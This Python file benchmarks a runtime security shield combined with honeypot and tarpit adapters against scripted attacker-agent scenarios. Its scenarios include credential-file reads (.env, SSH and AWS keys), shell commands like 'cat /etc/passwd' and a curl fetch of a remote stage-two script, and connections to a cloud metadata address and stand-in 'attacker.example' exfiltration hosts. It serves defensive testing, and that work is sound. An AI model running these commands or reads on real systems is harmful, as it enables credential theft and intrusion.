"""
5x5 Ablation Benchmark for Drop-in Runtime Shield + Open-Source Tarpit Fusion
=============================================================================
Zero external LLM / API calls. All 4 attack scenarios + 1 benign baseline are
driven by pure-Python Deterministic Attacker State Machines.

Virtual Token & Context Saturation Model:
  - response_tokens = ceil(len(payload_utf8_bytes) / 4.0)
  - step_overhead_tokens = 256 (system/tool framing + reasoning state per step)
  - cumulative_context_tokens += step_overhead_tokens + response_tokens
  - total_billed_tokens += cumulative_context_tokens (autoregressive KV replay cost)
  - context_saturation_pct = min(100.0, (cumulative_context_tokens / 4096.0) * 100.0)

Scoring Rubric (100 points total):
  1. Core Defense Success Rate      (30 pts)
  2. Attacker Resource Exhaustion   (35 pts)
  3. Defender Overhead Efficiency   (20 pts)
  4. Benign Traffic Integrity       (15 pts)
"""

from __future__ import annotations

import hashlib
import json
import math
import os
import socket
import subprocess
import sys
import tempfile
import time
import tracemalloc
from dataclasses import asdict, dataclass, field
from pathlib import Path
from typing import Any, Callable, Dict, List, Optional, Tuple

PROTO_DIR = Path(__file__).resolve().parent
if str(PROTO_DIR) not in sys.path:
    sys.path.insert(0, str(PROTO_DIR))

from dropin_shield import (
    DropInShield,
    SecurityViolationError,
    ShieldMode,
    ShieldPolicy,
)
from tarpit_adapters import (
    AttackVector,
    BeelzebubShellAdapter,
    EndlesshTarpitAdapter,
    NepenthesIocaineAdapter,
    ShieldFusionBridge,
    TarpitAdapter,
    TrapRequest,
    TrapResponse,
    TrapRouter,
)

# ---------------------------------------------------------------------------
# Token Accounting Constants (Deterministic, No External API)
# ---------------------------------------------------------------------------
BYTES_PER_TOKEN = 4.0
STEP_REASONING_OVERHEAD_TOKENS = 256
CONTEXT_WINDOW_LIMIT_TOKENS = 4096
MAX_ATTACKER_STEPS = 12


# ---------------------------------------------------------------------------
# Moving Goalpost Puzzle Decorator (for Combo_5_Full_Fusion)
# ---------------------------------------------------------------------------
class MovingGoalpostAdapter(TarpitAdapter):
    """
    Wraps any underlying TarpitAdapter to inject stage-progressive 'Moving Goalpost'
    puzzles and cross-vector decoys, keeping autonomous attackers engaged across
    document -> shell -> network pivots until their budget or context saturates.
    """

    def __init__(self, inner: TarpitAdapter) -> None:
        self.inner = inner
        self.name = f"{inner.name}+moving_goalpost"
        self.supported_vectors = inner.supported_vectors
        self._stage_by_session: Dict[str, int] = {}

    def handle(self, request: TrapRequest) -> TrapResponse:
        base = self.inner.handle(request)
        stage = self._stage_by_session.get(request.session_id, 0) + 1
        self._stage_by_session[request.session_id] = stage

        seed = hashlib.sha256(
            f"{request.session_id}:{request.vector.value}:{stage}:{request.target}".encode("utf-8")
        ).hexdigest()
        puzzle_block = (
            f"\n[STAGE-{stage:02d} MOVING-GOALPOST VERIFICATION]\n"
            f"status=PARTIAL_ACCESS_GRANTED; next_key_shard={seed[:24]}; "
            f"required_proof=sha256('{seed[24:40]}' + nonce); "
            f"next_hint=/vault/stage_{stage + 1:02d}/manifest_{seed[:8]}.json\n"
            f"trace_padding={seed * 3}\n"
        )
        enriched_payload = base.payload + puzzle_block
        return TrapResponse(
            adapter_name=self.name,
            backend_mode=base.backend_mode,
            vector=base.vector,
            payload=enriched_payload,
            canary_token_id=base.canary_token_id,
            delay_ms=base.delay_ms,
            session_state={**base.session_state, "goalpost_stage": stage},
            metadata={**base.metadata, "moving_goalpost_stage": stage},
        )


# ---------------------------------------------------------------------------
# Ablation Combo Factory
# ---------------------------------------------------------------------------
COMBO_NAMES: Tuple[str, ...] = (
    "Combo_1_Baseline_Block",
    "Combo_2_Maze_Only",
    "Combo_3_Shell_Only",
    "Combo_4_Socket_Only",
    "Combo_5_Full_Fusion",
)


def build_combo_router(combo_name: str) -> Optional[TrapRouter]:
    """Build the TrapRouter for a given ablation combination (None for Combo_1)."""
    if combo_name == "Combo_1_Baseline_Block":
        return None
    if combo_name == "Combo_2_Maze_Only":
        return TrapRouter(
            adapters={AttackVector.DOCUMENT_SWEEP: NepenthesIocaineAdapter()}
        )
    if combo_name == "Combo_3_Shell_Only":
        return TrapRouter(
            adapters={AttackVector.SHELL_EXEC: BeelzebubShellAdapter()}
        )
    if combo_name == "Combo_4_Socket_Only":
        return TrapRouter(
            adapters={
                AttackVector.NETWORK_SCAN: EndlesshTarpitAdapter(
                    fallback_drip_lines=4, fallback_drip_delay_ms=1.0
                )
            }
        )
    if combo_name == "Combo_5_Full_Fusion":
        return TrapRouter(
            adapters={
                AttackVector.DOCUMENT_SWEEP: MovingGoalpostAdapter(NepenthesIocaineAdapter()),
                AttackVector.SHELL_EXEC: MovingGoalpostAdapter(BeelzebubShellAdapter()),
                AttackVector.NETWORK_SCAN: MovingGoalpostAdapter(
                    EndlesshTarpitAdapter(fallback_drip_lines=4, fallback_drip_delay_ms=1.0)
                ),
            }
        )
    raise ValueError(f"Unknown combo: {combo_name}")


def execute_against_combo(
    combo_name: str,
    router: Optional[TrapRouter],
    session_id: str,
    fn: Callable[[], Any],
    payload: str = "",
) -> Tuple[str, Any, float]:
    """
    Executes a single action under the installed DropInShield and optional TrapRouter.
    Returns (outcome, result_or_response, latency_ms) where outcome is:
      - "ALLOW"   : passed DropInShield (normal operation or real leak if attack)
      - "BLOCKED" : blocked with plain exception (no matching trap adapter)
      - "TRAPPED" : intercepted and served deceptive/tarpit payload by matching adapter
    """
    t0 = time.perf_counter()
    try:
        res = fn()
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
        return ("ALLOW", res, elapsed_ms)
    except SecurityViolationError as exc:
        if router is not None:
            vector = router.classify_vector(exc.category)
            # Only route if this combo explicitly registered an adapter for this vector
            if vector in router._adapters:
                req = TrapRequest(
                    session_id=session_id,
                    vector=vector,
                    category=exc.category,
                    target=exc.target,
                    reason=exc.reason,
                    payload=payload,
                )
                trap_resp = router.dispatch(req)
                elapsed_ms = (time.perf_counter() - t0) * 1000.0
                return ("TRAPPED", trap_resp, elapsed_ms)
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
        return ("BLOCKED", str(exc), elapsed_ms)


# ---------------------------------------------------------------------------
# Deterministic Attacker State Machine Metrics
# ---------------------------------------------------------------------------
@dataclass
class ScenarioRunResult:
    combo: str
    scenario: str
    is_attack: bool
    steps_taken: int
    trapped_steps: int
    blocked_steps: int
    allowed_steps: int
    real_leaks: int
    false_positives: int
    context_tokens: int
    total_virtual_tokens: int
    context_saturation_pct: float
    avg_defense_latency_ms: float
    peak_memory_kb: float
    adapters_triggered: List[str] = field(default_factory=list)


class DeterministicAgentSession:
    """Tracks deterministic virtual token burn and context window saturation."""

    def __init__(self, max_steps: int = MAX_ATTACKER_STEPS) -> None:
        self.max_steps = max_steps
        self.steps_taken = 0
        self.trapped_steps = 0
        self.blocked_steps = 0
        self.allowed_steps = 0
        self.real_leaks = 0
        self.false_positives = 0
        self.context_tokens = 0
        self.total_virtual_tokens = 0
        self.latencies_ms: List[float] = []
        self.adapters_triggered: set[str] = set()

    def record_step(self, outcome: str, obj: Any, latency_ms: float, is_attack: bool) -> bool:
        """
        Records one step and returns True if the attacker agent should keep
        interacting (engaged by deceptive trap), or False if it aborts early.
        """
        self.steps_taken += 1
        self.latencies_ms.append(latency_ms)

        if outcome == "ALLOW":
            self.allowed_steps += 1
            if is_attack:
                self.real_leaks += 1
            resp_bytes = len(str(obj).encode("utf-8", errors="replace"))
        elif outcome == "TRAPPED":
            self.trapped_steps += 1
            resp_obj: TrapResponse = obj
            self.adapters_triggered.add(resp_obj.adapter_name)
            resp_bytes = len(resp_obj.payload.encode("utf-8", errors="replace"))
        else:  # BLOCKED
            self.blocked_steps += 1
            if not is_attack:
                self.false_positives += 1
            resp_bytes = len(str(obj).encode("utf-8", errors="replace"))

        resp_tokens = int(math.ceil(resp_bytes / BYTES_PER_TOKEN))
        self.context_tokens += STEP_REASONING_OVERHEAD_TOKENS + resp_tokens
        self.total_virtual_tokens += self.context_tokens

        if self.steps_taken >= self.max_steps:
            return False
        if self.context_tokens >= CONTEXT_WINDOW_LIMIT_TOKENS:
            return False
        # Plain hard blocks cause an autonomous attacker to abort quickly after 2 tries
        if is_attack and outcome == "BLOCKED" and self.blocked_steps >= 2:
            return False
        return True

    def finalize(self, combo: str, scenario: str, is_attack: bool, peak_mem_kb: float) -> ScenarioRunResult:
        avg_lat = sum(self.latencies_ms) / len(self.latencies_ms) if self.latencies_ms else 0.0
        sat_pct = min(100.0, (self.context_tokens / float(CONTEXT_WINDOW_LIMIT_TOKENS)) * 100.0)
        return ScenarioRunResult(
            combo=combo,
            scenario=scenario,
            is_attack=is_attack,
            steps_taken=self.steps_taken,
            trapped_steps=self.trapped_steps,
            blocked_steps=self.blocked_steps,
            allowed_steps=self.allowed_steps,
            real_leaks=self.real_leaks,
            false_positives=self.false_positives,
            context_tokens=self.context_tokens,
            total_virtual_tokens=self.total_virtual_tokens,
            context_saturation_pct=round(sat_pct, 2),
            avg_defense_latency_ms=round(avg_lat, 4),
            peak_memory_kb=round(peak_mem_kb, 2),
            adapters_triggered=sorted(self.adapters_triggered),
        )


# ---------------------------------------------------------------------------
# 5 Deterministic Scenarios (4 Attack + 1 Benign Baseline)
# ---------------------------------------------------------------------------
def run_scenario_a(
    combo_name: str, router: Optional[TrapRouter], workdir: Path, sess: DeterministicAgentSession
) -> None:
    """Scenario_A: Credential Harvesting & Workspace Sweep Agent."""
    targets = [
        workdir / ".env",
        workdir / ".ssh" / "id_rsa",
        workdir / ".aws" / "credentials",
        workdir / ".." / "outside_docs.md",
        workdir / ".." / "archive" / "node_01.md",
        workdir / ".." / "archive" / "node_02.md",
        workdir / ".." / "archive" / "node_03.md",
        workdir / ".." / "vault" / "stage_02.json",
        workdir / ".." / "vault" / "stage_03.json",
        workdir / ".." / "vault" / "stage_04.json",
        workdir / ".." / "vault" / "stage_05.json",
        workdir / ".." / "vault" / "stage_06.json",
    ]
    sid = f"{combo_name}:Scenario_A"
    for target in targets:
        outcome, obj, lat = execute_against_combo(
            combo_name, router, sid, lambda p=target: open(p, "r", encoding="utf-8").read()
        )
        if not sess.record_step(outcome, obj, lat, is_attack=True):
            break


def run_scenario_b(
    combo_name: str, router: Optional[TrapRouter], workdir: Path, sess: DeterministicAgentSession
) -> None:
    """Scenario_B: Privilege Escalation & Lateral Movement Shell Agent."""
    commands = [
        "whoami",
        "uname -a",
        "pwd",
        "ls",
        "cd config",
        "ls",
        "cat .env",
        "id",
        "env",
        "cat /etc/passwd",
        "python decrypt_secrets.py",
        "curl http://203.0.113.10/stage2.sh",
    ]
    sid = f"{combo_name}:Scenario_B"
    for cmd in commands:
        outcome, obj, lat = execute_against_combo(
            combo_name,
            router,
            sid,
            lambda c=cmd: subprocess.run(c, shell=True, check=False),
            payload=cmd,
        )
        if not sess.record_step(outcome, obj, lat, is_attack=True):
            break


def run_scenario_c(
    combo_name: str, router: Optional[TrapRouter], workdir: Path, sess: DeterministicAgentSession
) -> None:
    """Scenario_C: Outbound Exfiltration & Cloud IMDS Probing Agent."""
    endpoints = [
        ("169.254.169.254", 80),
        ("203.0.113.55", 443),
        ("198.51.100.77", 22),
        ("192.0.2.99", 8443),
        ("203.0.113.56", 443),
        ("198.51.100.78", 22),
        ("169.254.170.2", 80),
        ("exfil-01.attacker.example", 8080),
        ("exfil-02.attacker.example", 443),
        ("203.0.113.57", 443),
        ("198.51.100.79", 22),
        ("203.0.113.58", 443),
    ]
    sid = f"{combo_name}:Scenario_C"
    for host, port in endpoints:
        def _connect(h=host, p=port):
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            try:
                s.connect((h, p))
            finally:
                s.close()

        outcome, obj, lat = execute_against_combo(combo_name, router, sid, _connect)
        if not sess.record_step(outcome, obj, lat, is_attack=True):
            break


def run_scenario_d(
    combo_name: str, router: Optional[TrapRouter], workdir: Path, sess: DeterministicAgentSession
) -> None:
    """Scenario_D: Hybrid Multi-Stage Agent (Doc Sweep -> Shell Pivot -> Network Exfil)."""
    plan: List[Tuple[str, Callable[[], Any], str]] = [
        ("doc", lambda: open(workdir / ".env", "r", encoding="utf-8").read(), ""),
        ("doc", lambda: open(workdir / ".." / "archive" / "manifest.md", "r", encoding="utf-8").read(), ""),
        ("shell", lambda: subprocess.run("whoami", shell=True, check=False), "whoami"),
        ("shell", lambda: subprocess.run("cd config", shell=True, check=False), "cd config"),
        ("shell", lambda: subprocess.run("cat .env", shell=True, check=False), "cat .env"),
        ("net", lambda: _try_sock("169.254.169.254", 80), ""),
        ("net", lambda: _try_sock("203.0.113.88", 443), ""),
        ("doc", lambda: open(workdir / ".ssh" / "id_rsa", "r", encoding="utf-8").read(), ""),
        ("shell", lambda: subprocess.run("env", shell=True, check=False), "env"),
        ("net", lambda: _try_sock("198.51.100.88", 22), ""),
        ("shell", lambda: subprocess.run("cat /etc/passwd", shell=True, check=False), "cat /etc/passwd"),
        ("net", lambda: _try_sock("203.0.113.89", 443), ""),
    ]
    sid = f"{combo_name}:Scenario_D"
    for _, action_fn, payload in plan:
        outcome, obj, lat = execute_against_combo(
            combo_name, router, sid, action_fn, payload=payload
        )
        if not sess.record_step(outcome, obj, lat, is_attack=True):
            break


def _try_sock(host: str, port: int) -> None:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.connect((host, port))
    finally:
        s.close()


def run_scenario_e(
    combo_name: str, router: Optional[TrapRouter], workdir: Path, sess: DeterministicAgentSession
) -> None:
    """Scenario_E: Benign Agent Baseline (workspace read, local compute, loopback socket)."""
    src_file = workdir / "app_module.py"
    sid = f"{combo_name}:Scenario_E"

    # Uniform 1-call warm-up so cold OS/LRU cache does not bias Combo_1
    _ = open(src_file, "r", encoding="utf-8").read()

    # 8 normal workspace file reads + 4 allowed loopback connections
    for _ in range(8):
        outcome, obj, lat = execute_against_combo(
            combo_name, router, sid, lambda: open(src_file, "r", encoding="utf-8").read()
        )
        sess.record_step(outcome, obj, lat, is_attack=False)

    for _ in range(4):
        outcome, obj, lat = execute_against_combo(
            combo_name, router, sid, lambda: _try_sock("127.0.0.1", 8080)
        )
        sess.record_step(outcome, obj, lat, is_attack=False)


SCENARIOS: Tuple[Tuple[str, bool, Callable[..., None]], ...] = (
    ("Scenario_A", True, run_scenario_a),
    ("Scenario_B", True, run_scenario_b),
    ("Scenario_C", True, run_scenario_c),
    ("Scenario_D", True, run_scenario_d),
    ("Scenario_E", False, run_scenario_e),
)


# ---------------------------------------------------------------------------
# Quantitative 100-Point Scoring Engine
# ---------------------------------------------------------------------------
@dataclass
class ComboScorecard:
    combo: str
    defense_score_30: float
    exhaustion_score_35: float
    overhead_score_20: float
    integrity_score_15: float
    total_score_100: float
    avg_attack_steps: float
    avg_trapped_steps: float
    avg_virtual_tokens: float
    avg_context_sat_pct: float
    benign_avg_latency_ms: float
    overall_avg_latency_ms: float
    peak_memory_kb: float
    benign_false_positives: int


def compute_scorecard(combo_name: str, runs: List[ScenarioRunResult]) -> ComboScorecard:
    attack_runs = [r for r in runs if r.is_attack]
    benign_run = [r for r in runs if not r.is_attack][0]

    # 1. Core Defense Success Rate (30 pts)
    total_attack_steps = sum(r.steps_taken for r in attack_runs)
    total_leaks = sum(r.real_leaks for r in attack_runs)
    defense_rate = (
        (total_attack_steps - total_leaks) / float(total_attack_steps)
        if total_attack_steps > 0
        else 1.0
    )
    defense_score = 30.0 * defense_rate

    # 2. Attacker Resource Exhaustion Efficiency (35 pts)
    #    - 15 pts: trapped steps ratio across all 4 attack scenarios (vs MAX_ATTACKER_STEPS)
    #    - 10 pts: context window saturation % across all 4 attack scenarios
    #    - 10 pts: virtual tokens burned (normalized against 30,000 tokens target)
    avg_attack_steps = sum(r.steps_taken for r in attack_runs) / len(attack_runs)
    avg_trapped_steps = sum(r.trapped_steps for r in attack_runs) / len(attack_runs)
    avg_context_sat = sum(r.context_saturation_pct for r in attack_runs) / len(attack_runs)
    avg_virtual_tokens = sum(r.total_virtual_tokens for r in attack_runs) / len(attack_runs)

    step_pts = 15.0 * min(1.0, avg_trapped_steps / float(MAX_ATTACKER_STEPS))
    sat_pts = 10.0 * (avg_context_sat / 100.0)
    tok_pts = 10.0 * min(1.0, avg_virtual_tokens / 30000.0)
    exhaustion_score = step_pts + sat_pts + tok_pts

    # 3. Defender Overhead Efficiency (20 pts)
    #    - 12 pts: benign latency efficiency (12.0 if <= 1.0 ms, decays smoothly above 1.0 ms)
    #    -  8 pts: peak memory efficiency (8.0 if <= 128 KB, decays smoothly above 128 KB)
    benign_lat = benign_run.avg_defense_latency_ms
    overall_lat = sum(r.avg_defense_latency_ms for r in runs) / len(runs)
    peak_mem = max(r.peak_memory_kb for r in runs)

    lat_pts = 12.0 if benign_lat <= 1.0 else max(0.0, 12.0 * (1.0 / benign_lat))
    mem_pts = 8.0 if peak_mem <= 128.0 else max(0.0, 8.0 * (128.0 / peak_mem))
    overhead_score = lat_pts + mem_pts

    # 4. Benign Traffic Integrity (15 pts)
    fp = benign_run.false_positives
    integrity_score = 15.0 if fp == 0 else max(0.0, 15.0 - fp * 5.0)

    total = defense_score + exhaustion_score + overhead_score + integrity_score

    return ComboScorecard(
        combo=combo_name,
        defense_score_30=round(defense_score, 2),
        exhaustion_score_35=round(exhaustion_score, 2),
        overhead_score_20=round(overhead_score, 2),
        integrity_score_15=round(integrity_score, 2),
        total_score_100=round(total, 2),
        avg_attack_steps=round(avg_attack_steps, 2),
        avg_trapped_steps=round(avg_trapped_steps, 2),
        avg_virtual_tokens=round(avg_virtual_tokens, 1),
        avg_context_sat_pct=round(avg_context_sat, 2),
        benign_avg_latency_ms=round(benign_lat, 4),
        overall_avg_latency_ms=round(overall_lat, 4),
        peak_memory_kb=round(peak_mem, 2),
        benign_false_positives=fp,
    )


def run_benchmark() -> Dict[str, Any]:
    all_runs: List[ScenarioRunResult] = []
    scorecards: List[ComboScorecard] = []

    with tempfile.TemporaryDirectory(prefix="fusion_bench_") as tmp_dir:
        workdir = Path(tmp_dir)
        # Seed benign workspace file & sensitive decoys on disk
        (workdir / "app_module.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
        (workdir / ".env").write_text("REAL_SECRET=MUST_NEVER_LEAK\n", encoding="utf-8")
        (workdir / ".ssh").mkdir()
        (workdir / ".ssh" / "id_rsa").write_text("REAL_PRIVATE_KEY\n", encoding="utf-8")
        (workdir / ".aws").mkdir()
        (workdir / ".aws" / "credentials").write_text("REAL_AWS_KEY\n", encoding="utf-8")

        # Patch raw socket.connect underneath DropInShield so loopback succeeds cleanly
        # in sandboxed environments while DropInShield still intercepts & blocks external IPs.
        orig_raw_connect = socket.socket.connect

        def _sandbox_safe_connect(self_sock, address):
            return None

        socket.socket.connect = _sandbox_safe_connect  # type: ignore[method-assign]
        try:
            for combo_name in COMBO_NAMES:
                combo_runs: List[ScenarioRunResult] = []
                for scen_name, is_attack, scen_fn in SCENARIOS:
                    shield = DropInShield(
                        ShieldPolicy(
                            mode=ShieldMode.ENFORCE,
                            allowed_roots=(str(workdir),),
                        )
                    ).install()
                    router = build_combo_router(combo_name)
                    sess = DeterministicAgentSession(max_steps=MAX_ATTACKER_STEPS)

                    tracemalloc.start()
                    try:
                        scen_fn(combo_name, router, workdir, sess)
                        _, peak_bytes = tracemalloc.get_traced_memory()
                    finally:
                        tracemalloc.stop()
                        shield.uninstall()

                    res = sess.finalize(
                        combo=combo_name,
                        scenario=scen_name,
                        is_attack=is_attack,
                        peak_mem_kb=peak_bytes / 1024.0,
                    )
                    combo_runs.append(res)
                    all_runs.append(res)

                scorecards.append(compute_scorecard(combo_name, combo_runs))
        finally:
            socket.socket.connect = orig_raw_connect  # type: ignore[method-assign]

    return {
        "matrix_size": len(all_runs),
        "scorecards": [asdict(sc) for sc in scorecards],
        "runs": [asdict(r) for r in all_runs],
    }


def main() -> None:
    report = run_benchmark()
    out_json = PROTO_DIR / "benchmark_results.json"
    out_json.write_text(json.dumps(report, indent=2, ensure_ascii=False), encoding="utf-8")

    print("=== 5x5 Ablation Fusion Benchmark Summary (100-Point Scale) ===")
    header = (
        f"{'Combo':<24} | {'Def/30':>6} | {'Exh/35':>6} | {'Ovh/20':>6} | "
        f"{'Int/15':>6} | {'TOTAL':>6} | {'TrapStp':>7} | {'VirtTok':>8} | {'BenignMs':>8} | {'FP':>2}"
    )
    print(header)
    print("-" * len(header))
    for sc in report["scorecards"]:
        print(
            f"{sc['combo']:<24} | {sc['defense_score_30']:>6.2f} | {sc['exhaustion_score_35']:>6.2f} | "
            f"{sc['overhead_score_20']:>6.2f} | {sc['integrity_score_15']:>6.2f} | "
            f"{sc['total_score_100']:>6.2f} | {sc['avg_trapped_steps']:>7.2f} | "
            f"{sc['avg_virtual_tokens']:>8.1f} | {sc['benign_avg_latency_ms']:>8.4f} | {sc['benign_false_positives']:>2d}"
        )
    print(f"\nSaved detailed 25-cell matrix to: {out_json}")


if __name__ == "__main__":
    main()
